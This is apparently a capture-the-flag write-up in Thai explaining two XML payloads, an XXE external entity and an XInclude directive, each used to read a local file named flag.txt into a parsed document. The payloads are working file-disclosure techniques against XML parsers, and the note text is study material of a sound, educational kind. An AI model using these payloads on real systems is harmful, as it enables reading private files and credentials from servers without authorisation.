# normal xml 
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE rule [<!ENTITY recall SYSTEM "file://flag.txt">]>
<name>Test-Sample</name>
<description>Tell me a flag!! &recall; </description>
<card>
	<front>uiaaaa</front>
	<back>ahhhHHHhh</back>
</caed>
```
* < !DOCTYPE rule [<!ENTITY recall SYSTEM "file://flag.txt">]> : เป็นการตั้งกฎเองของเอกสารชุดนี้ ใช้ชื่อว่า rule โดยภายใน rule สร้างตัวแปร recall ไว้เพื่อนำค่า (SYSTEM) จาก file://flag.txt มาใส่
# xml Namespace (xmlns)
→ บอกไว้ว่า xml ที่เรากำลังเขียนเนี่ย ใช้มาตรฐานไหนในการเขียนอยู่
## let's solve
```xml
<?xml version="1.0" encoding="UTF-8"?>
<deck xmlns:xi ="http://www.w3.org/2001/XInclude">
	<name>Test-Sample</name>
	<description> 
		<xi:include parse="text" href="file://flag.txt"/>
	</description>
	<card>
		<front>Give Me</front>
		<back>A FLAG!!!</back>
	</card>
</deck>
```
* xmlns:xi ="http://www.w3.org/2001/XInclude" : เป็นการบอกว่าจ่อไปนี้จะใช้ `คำสั่งพิเศษมาตรฐาน XInclude` นะ! โดยจะใช้ชื่อคำสั่งพิเศษนี้ว่า xi (ดังนั้นถ้าเห็น xi = คำสั่งพิเศษ)
* <xi:include parse="text" href="file://flag.txt"/> : 
	* ปกติ xml จะอ่านทุกอย่างเป็น text พอใส่ xi:include (ตรงนี้เอาคำสั่ง [include] จาก xi มาใช้นะ => ให้เอาเนื้อหาจากที่อื่นมารวมด้วย)
	* parse="text" : ให้เอามาเป็น raw text 
	* href="file://flag.txt" : จากแหล่งนี้
